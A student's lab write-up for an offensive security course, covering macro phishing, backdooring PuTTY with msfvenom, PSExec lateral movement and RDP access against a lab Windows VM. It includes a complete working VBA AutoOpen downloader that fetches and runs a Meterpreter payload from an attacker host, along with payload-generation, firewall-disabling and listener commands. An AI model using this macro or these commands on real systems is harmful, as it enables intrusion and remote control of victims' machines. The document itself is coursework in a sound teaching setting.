# SEC335: Initial Access and Execution Techniques - Phishing, Backdooring, and Lateral Movement
 
## Lab Environment Setup
 
Document your environment before starting the tasks (Windows 10 VM on Proxmox, champuser/admin access, Kali/attack VM with Metasploit, network connectivity between the two).
 
```bash
ping 10.0.17.53
ping 10.0.17.37
```
 
<img width="413" height="98" alt="image" src="https://github.com/user-attachments/assets/c80377bf-30fc-4707-9a73-cb8ec5970d48" />

<img width="414" height="123" alt="image" src="https://github.com/user-attachments/assets/6fb62c91-7ed7-431f-8233-f5ce05050b25" />

```bash
msfconsole -v
```
 
<img width="193" height="43" alt="image" src="https://github.com/user-attachments/assets/e9773b88-c2f2-4b3f-b3ed-3a96d5211d16" />

Confirm Microsoft Word was installed successfully on the Windows 10 host as champuser.
 
<img width="905" height="699" alt="image" src="https://github.com/user-attachments/assets/558bf06f-c878-4742-af41-7c84e219e53c" />
 
---
 
## Task 1: Macro Creation and Delivery (25 pts)
 
**Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload from your Metasploit handler.
 
**MITRE ATT&CK Technique ID:** T1059.005 (Command and Scripting Interpreter: Visual Basic), the macro itself. Also related: T1566 (Phishing, the delivery vector) and T1204 (User Execution, opening the doc/enabling content)
 
### Open Word and create the AutoOpen macro
 
Navigate to View > Macros > View Macros, enter `AutoOpen` as the Macro Name, and click Create.
 
<img width="880" height="448" alt="image" src="https://github.com/user-attachments/assets/ac27e0a6-dcbd-4c06-a83f-8437b15aff73" />
 
### Paste and configure the macro code
 
Paste the provided macro code into the VBA editor and replace `YOUR_ACTUAL_IP` (and `PORT`) with your attack VM's IP and listener port.
 
```vba
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://10.0.17.37:8000/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------
 
    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub
 
ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
 
<img width="502" height="402" alt="image" src="https://github.com/user-attachments/assets/092a38d1-57c7-48ad-b12b-9eb8bfc985e2" />

[**Video:  VBA editor with macro code being pasted**](https://drive.google.com/file/d/1T0witnZ3QffzsjIRVzPt64OiLkK7KFD-/view?usp=sharing)

 
### Generate the payload and serve it over HTTP
 
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<10.0.17.37> LPORT=<6000> -f exe -o RAT.exe
python3 -m http.server 8000 
```
 
<img width="434" height="239" alt="image" src="https://github.com/user-attachments/assets/5c9bb1c4-1c57-43be-9a6d-dfeb90e81599" />
<img width="292" height="92" alt="image" src="https://github.com/user-attachments/assets/30de31e5-d382-4103-b089-93db42d52ae2" />

### Set up the Metasploit listener
 
```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.37
set LPORT 6000
run
```
 
<img width="410" height="118" alt="image" src="https://github.com/user-attachments/assets/b10c2871-6bea-4d81-acae-f5647c9f9f37" />
 
Click the Play button in the VBA editor to run `AutoOpen`.

[**Video: macro executing and the download occurring**](https://drive.google.com/file/d/1AeUAGONH91i76W8b1aedKbmRzRA5kZzL/view?usp=sharing)

 
### Verify the Meterpreter session
 
```bash
sessions -l
sessions -i <SESSION_ID>
```
<img width="" height="" alt="image" src="" />
>TODO: caption (Meterpreter session established — required deliverable #3)

[**Video: Showing sessions**](https://drive.google.com/file/d/1LZInDg9T5Q0nfRAi0srhopMIZyLCQ3O5/view?usp=sharing)
 
### Explanation: How this macro achieves code execution
 
`AutoOpen` is a reserved VBA macro name that Word invokes automatically the moment the document is opened and macros are enabled, no further user interaction is required. Once triggered, the macro uses the `MSXML2.XMLHTTP` object to issue an HTTP GET request to the attacker's server and pull down the payload as raw bytes. Because HTTP responses arrive as text by default, the macro switches to an `ADODB.Stream` object in binary mode (`Type = 1`) to correctly write those bytes to disk as a valid `.exe` (`launcher.exe`) in the user's Documents folder — a plain file write would corrupt the binary. Finally, `WScript.Shell.Run` spawns the saved executable in a hidden window (`0` for window style), handing off execution to the downloaded payload, which in this lab is a Meterpreter stager that calls back to the attacker's listener. The whole chain — trigger, download, save, execute — happens within seconds of the document being opened, with no separate click required from the victim.
 
### Kill session and restart listener
 
```bash
sessions -K
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACK_VM_IP>
set LPORT <PORT>
run
```
<img width="325" height="121" alt="image" src="https://github.com/user-attachments/assets/aa4222a9-bb0f-4c97-8b20-e4bd514fcd26" />

### Questions to Answer
 
1. Why is the "AutoOpen" macro name significant?

`AutoOpen` is one of the reserved Word macro names that the application recognizes and executes automatically on document open. Any other macro name would sit until the user manually ran it, which would never happens in a real phishing scenario. Naming it `AutoOpen` is what turns "open an attachment" into "run code," collapsing the required victim interaction down to opening the file and clicking "Enable Content."

2. What defensive measures can organizations implement to block macro-based attacks?

Disable macros from the internet by default via Group Policy, restrict execution to macros signed by a trusted certificate, filter macro enabled attachments at the email gateway, and run regular phishing-awareness training so users are less likely to enable content on an unexpected document.

---
 
## Task 2: Backdoor an Executable (25 pts)
 
**Objective:** Embed a Meterpreter payload into a legitimate Windows executable using msfvenom while preserving its original functionality.
 
**MITRE ATT&CK Technique ID:** T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain) is the primary. Also T1036 (Masquerading, the backdoored file presents as the legitimate app)
 
### Download a legitimate executable
 
Identify the legitimate Windows program you will backdoor (e.g., PuTTY, WinSCP).
 
I will be using PuTTY for this task, specifically the binary downloaded [here](https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe)
 

### Backdoor the executable with msfvenom
 
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACK_VM_IP> LPORT=<PORT> \
  -x <PATH_TO_ORIGINAL_EXE> -k -f exe -o <BACKDOORED_EXE_NAME>.exe
```
<img width="473" height="163" alt="image" src="https://github.com/user-attachments/assets/b7f89876-849e-4c19-b1ba-6f0af985e194" />

```
# flags to know
-x - use the real putty.exe as the template
-k - keeps the original execution untouched to not disturb operability
-o - output the backdoored binary
```
 
### Set up the Metasploit listener
 
```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <ATTACK_VM_IP>
set LPORT <PORT>
run
```

<img width="459" height="209" alt="image" src="https://github.com/user-attachments/assets/80ad9d99-8434-439a-bbf5-bcbfc0d0aa93" />

### Transfer the backdoored exe to the windows VM

```
python3 -m http.server 8000
```

### Execute the backdoored program and verify the session
 
```bash
sessions -l
sessions -i <SESSION_ID>
getuid
```
<img width="459" height="311" alt="image" src="https://github.com/user-attachments/assets/819087a3-acf8-46cc-b11a-fbe244b07ead" />

### Verify original functionality still works
 
Demonstrate the backdoored application still performs its normal function (e.g., PuTTY still connects to an SSH server).
 
<img width="422" height="409" alt="image" src="https://github.com/user-attachments/assets/2064e991-14df-4575-b09e-1829e5a86162" />

[**Video pt 1**](https://drive.google.com/file/d/1nBFD-Y6AsKruVV0jfn3DEfp2eWTwI1UJ/view?usp=sharing)
[ **Video pt 2**](https://drive.google.com/file/d/1X9uG1baI2kGQrTvwNv-J8Xe1M-UpJfxV/view?usp=sharing)
 
### Explanation: How this technique achieves persistence and evasion
 
`msfvenom`'s `-x` flag wraps the Meterpreter payload around a legitimate template executable, and `-k` ("keep") launches that payload on its own thread separate from the original program's main execution path. The result is a single file that when run does two things at once: it executes the real application exactly as the user expects, and it makes a reverse connection back to the attacker's listener in the background. This is evasive because there's no separate suspicious file for the user to notice. The maliciousness is inside the software the user already runs. It's not "persistence" in the sense of surviving reboot on its own, but every time the user launches the trojan app, the attacker gets another for a callback, which is functionally similar to persistence as long as the user keeps using that program.
 

### Questions to Answer
 
1. Why is it difficult for antivirus software to detect backdoored executables?

Traditional AV relies heavily on signature matching against known malicious file hashes and byte patterns. Because msfvenom can regenerate a payload with a different template, encoder, or padding on every build, the resulting file's hash and byte content are unique each time, so signatures trained on previous samples don't match. The payload also executes inside an otherwise legitimate binary, which can pass soft checks that AV engines partly rely on. Detection improves with dynamic/behavioral EDR that watches for the process spawning a second thread that opens a network connection, but static file scanning alone is often insufficient.

2. How could an attacker distribute a backdoored executable at scale?

Common ways include hosting the trojanized file on a fake download site made to rank in search results (SEO poisoning), advertising that redirects users to a malicious download link, compromising a legitimate software vendor's website or update/build server, seeding it on torrent sites as "cracked" software, or mass emailing it as a phishing attachment or link.

3. What is the risk of using unsigned or unverified software from third-party sources?

There's no cryptographic guarantee that the file came from the actual vendor or hasn't been modified in transit/at rest, so it could already be backdoored before the user ever downloads it. Unsigned software also won't reliably receive vendor security patches, and shifts all trust onto the download source itself, which may have no accountability if it turns out to be malicious or compromised.
---
 
## Task 3: Credential-Based Lateral Movement with PSExec (25 pts)
 
**Objective:** Use stolen champuser credentials with Metasploit's PSExec module to gain remote access, then enumerate the host with Meterpreter.
 
**MITRE ATT&CK Technique ID:** T1021.002 (Remote Services: SMB/Windows Admin Shares) is how PSExec-style tools move laterally over SMB. Also related is T1078 (Valid Accounts, the stolen champuser credentials)
 
### Lab Setup: Registry Key and Firewall
 
Add the required registry key on the Windows 10 VM to allow PSExec (non-admin token filtering bypass), then disable the Windows Firewall for this exercise.
 
```cmd
REG ADD HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\system /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

<img width="989" height="66" alt="image" src="https://github.com/user-attachments/assets/eecd1a9b-4855-45dc-968f-dd78b0d30577" />
 
```cmd
netsh advfirewall set allprofiles state off
```

<img width="484" height="44" alt="image" src="https://github.com/user-attachments/assets/deb327ed-061f-4816-b29b-3c7042243b5e" />

 
### Configure the PSExec module in Metasploit
 
```bash
msfconsole
use exploit/windows/smb/psexec
set RHOSTS <WINDOWS_10_VM_IP>
set SMBUser champuser
set SMBPass <CHAMPUSER_PASSWORD>
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST <ATTACK_VM_IP>
set LPORT <NON_DEFAULT_PORT>
```

<img width="454" height="212" alt="image" src="https://github.com/user-attachments/assets/c89fea2d-1a64-48d5-94bf-da8531313f25" />
 
### Execute the module and verify the session
 
```bash
run
getuid
```
 
### Enumeration Commands (document each of the 9 below)
 
For each command: exact command run, screenshot/clip, and an explanation of what the output reveals to an attacker.
 
#### 1. ipconfig
```
ipconfig
```
This reveals the host's internal network configuration; IP address, subnet mask, default gateway, and DNS servers. It tells the attacker which network segment the compromised host sits on and what other internal IP ranges might be reachable for lateral movement.
 
#### 2. sysinfo
```
sysinfo
```
This reveals the OS name, build/version, architecture, and whether the host is joined to a domain or not. Knowing the patch version helps the attacker pick working exploits, and domain membership whether compromising this one host could be leading into a broader AD environment.

#### 3. ps
```
ps
```

This lists all running processes, which lets the attacker identify installed security software, spot other logged in users' processes, and find applications that could be worth targeting next.

#### 4. netstat -an
```
netstat -an
```

This shows all active and listening network connections on the host. It also shows other systems this machine regularly talks to (pivot targets?) and any locally listening services that could be exploited or that indicate internal infrastructure.

#### 5. arp -a
```
arp -a
```

This lists the host's ARP cache; other devices on the same local subnet it has recently communicated with. It's a fast way to map nearby live hosts on the local network segment without generating a full port scan, which is quieter and less likely to trigger alerts.


#### 6. route (or: `route print` in a shell)
```
route
```

This shows the host's routing table, revealing additional network segments it can reach beyond its immediate subnet such as VPN routes, secondary NICs, static routes to other VLANs, which is useful for planning where to pivot to next.


#### 7. getprivs
```
getprivs
```

This lists the Windows privileges available to the current token (SeDebugPrivilege, SeImpersonatePrivilege). It tells the attacker whether the compromised account has enough rights to escalate privileges or perform sensitive actions without needing a separate privilege escalation exploit.


#### 8. run post/windows/gather/enum_logged_on_users
```
run post/windows/gather/enum_logged_on_users
```

This enumerates which user accounts are currently or recently logged onto the host. It helps the attacker identify targets of higher value, like an active session admin account, worth targeting for credential theft or impersonation.

#### 9. run post/windows/gather/enum_applications
```
run post/windows/gather/enum_applications
```

This lists installed applications on the host. It can reveal outdated or vulnerable software worth exploiting, remote access or admin tools already present that the attacker could reuse, and general information about the host's role in the environment.

### Screenshare Module
 
```bash
use post/windows/manage/screen_spy
set SESSION <SESSION_ID>
run
```

[**Video part 1: Enumeration**](https://drive.google.com/file/d/1qmVmNIE7tPZ16rCU6Wxu0A7ddaQxjIZV/view?usp=sharing)
[**Video part 2: Screenshare Module**](https://drive.google.com/file/d/11Et_auXgZRphyPdlea5n4cKPV9nAleGd/view?usp=drive_link)
 
### Questions to Answer
 
1. Why would you use reverse_https instead of reverse_tcp?

reverse_https wraps the C2 traffic in TLS encrypted HTTPS, which is one of the most common protocols on any network and blends in with ordinary web browsing. A raw reverse_tcp connection is plaintext and uses no standard application layer protocol, making it far easier for network monitoring, IDS/IPS, and packet inspection to flag as weird. The encryption also hides the content of the C2 traffic from anyone doing basic packet capture analysis.

2. Why is using a non-default port important for operational security?

   Port 4444 is Metasploit's default listener port, and it's specifically called out in threat hunting playbooks, IDS signatures, and SOC detection rules as a strong indicator of Metasploit activity. Choosing an uncommon or web traffic adjacent port (like 443 or 8443) avoids an easy Identification and makes the traffic look more like legitimate outbound connections, improving the attacker's chances of staying undetected.

3. Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why?

   Netstat -an was the most valueble, it listed directly the other IP addresses the machine is actively communicating with and the ports involved, basically a ready made target list for attackers to go down the line with. Any address showing an established connection is a system this host already talks to, meaning there's likely a trust relationship, shared service, or network path already open to it, which lowers the effort needed to pivot there next, and because it shows active communication and not just a presence on a subnet like arp -a, an attacker can prioritize the host target is actively talking to rather than one that's just reachable by the host

4. How does the getuid output confirm the stolen credential attack was successful?

   Getuid reports the Windows account context the Meterpreter session is actually running as. Seeing it return champuser essentially confirms that authentication succeeded specifically because of those stolen credentials, and ties the session directly back to the credential attack path being demonstrated.
---
 
## Task 4: RDP as Initial Access (25 pts)
 
**Objective:** Enable RDP on the Windows 10 target and establish a graphical remote session using compromised (champuser) credentials.
 
**MITRE ATT&CK Technique ID:** T1021.001 (Remote Services: Remote Desktop Protocol) — related: T1078 (Valid Accounts, the compromised champuser credentials used to authenticate)
 
### Enable RDP on the Windows 10 VM
 
Enable Remote Desktop via System Properties, Group Policy, or the registry/firewall commands below.
 
```cmd
REG ADD "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=yes
```

 
### Verify RDP is listening on port 3389
 
```cmd
netstat -an | findstr 3389
```
<img width="" height="" alt="image" src="" />

 
### Connect from the attack VM with xfreerdp3
 
```bash
xfreerdp3 /u:champuser /p:<CHAMPUSER_PASSWORD> /v:<WINDOWS_10_VM_IP> /cert:ignore
```
[**Video: RDP client connection command from the attack VM through to the desktop appearing, with a brief exploration of the remote desktop to prove interactive access:**](https://drive.google.com/file/d/1R1KE8CMq0IDMARmgcU65-ukkFIluYZ8R/view?usp=sharing)

 
### Explanation: How RDP is used for initial access and lateral movement
 
Once an attacker has valid credentials — whether from phishing, credential dumps, brute forcing, or a prior compromise — RDP gives them a fully interactive, graphical session that looks identical to a legitimate remote administrator or employee logging in. Because RDP is a normal, widely-used business tool, connections often don't stand out the way a raw reverse shell would, especially if the source IP and account are already trusted or if the organization allows RDP broadly. Groups like Scattered Spider and LAPSUS$ have used exactly this pattern: obtain valid credentials through social engineering, then authenticate via RDP directly rather than relying on malware, which reduces the number of detectable artifacts an EDR product would otherwise catch. From there, the attacker has hands-on-keyboard access to browse files, run GUI tools, and move to other systems the account has access to, blending "legitimate remote work" with actual intrusion activity.
 
### Questions to Answer
 
1. How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?

   RDP provides a full graphical desktop identical to sitting at the machine, but it's harder to script or automate across many hosts and it creates a visible interactive logon session the legitimate user could notice. Meterpreter has no GUI is rendered to the attacker, but it's scriptable, supports automated post exploit modules, can run in the background without an interactive desktop session, and is easier to chain across multiple compromised hosts at once.

2. Why is RDP a preferred method for attackers who want to interact with a graphical environment?

   Some tasks are simply faster or only possible with a GUI, browsing an unfamiliar file structure, using GUI only internal tools, interacting with visual dashboards, or navigating software that has no scriptable interface. RDP gives the attacker the exact same experience a legitimate user or admin has, without needing to translate every action into a cli equivalent.

3. What network monitoring indicators would suggest unauthorized RDP access?

   Logons at unusual hours or from unfamiliar source IPs, a spike in failed RDP authentication attempts (possible brute forcing), one account authenticating via RDP to many different hosts in a short window, RDP connections immediately following another suspicious event like a phishing click, inbound port 3389 traffic from unexpected internal subnets or external addresses, and Windows Event ID 4624 logon type 10 (RemoteInteractive) entries tied to accounts that don't normally use RDP.

4. How can organizations restrict RDP access to reduce the attack surface?

   Disable RDP on hosts that don't need it; never expose RDP directly to the internet, require a VPN or RDP Gateway/jump box first, require mfa for RDP logons; restrict allowed source IPs via firewall rules to known management ranges; enforce strong, unique passwords and account lockout policies; and actively monitor/alert on RDP logon events, especially for privileged accounts.
---
 
## Reflection
 
1. What did you like the most about this exercise?
   I really enjoyed the active view of how information reconnaissance is done with the lolbins we researched, as well as being able to go through the motions multiple times in order to get the process down pat.
2. What did you like the least about this exercise?
   I think the first two parts worked the least for me, I just had a lot of trouble and in perspective to the other two parts which I found quite easy it just wasn't as enjoyable
 
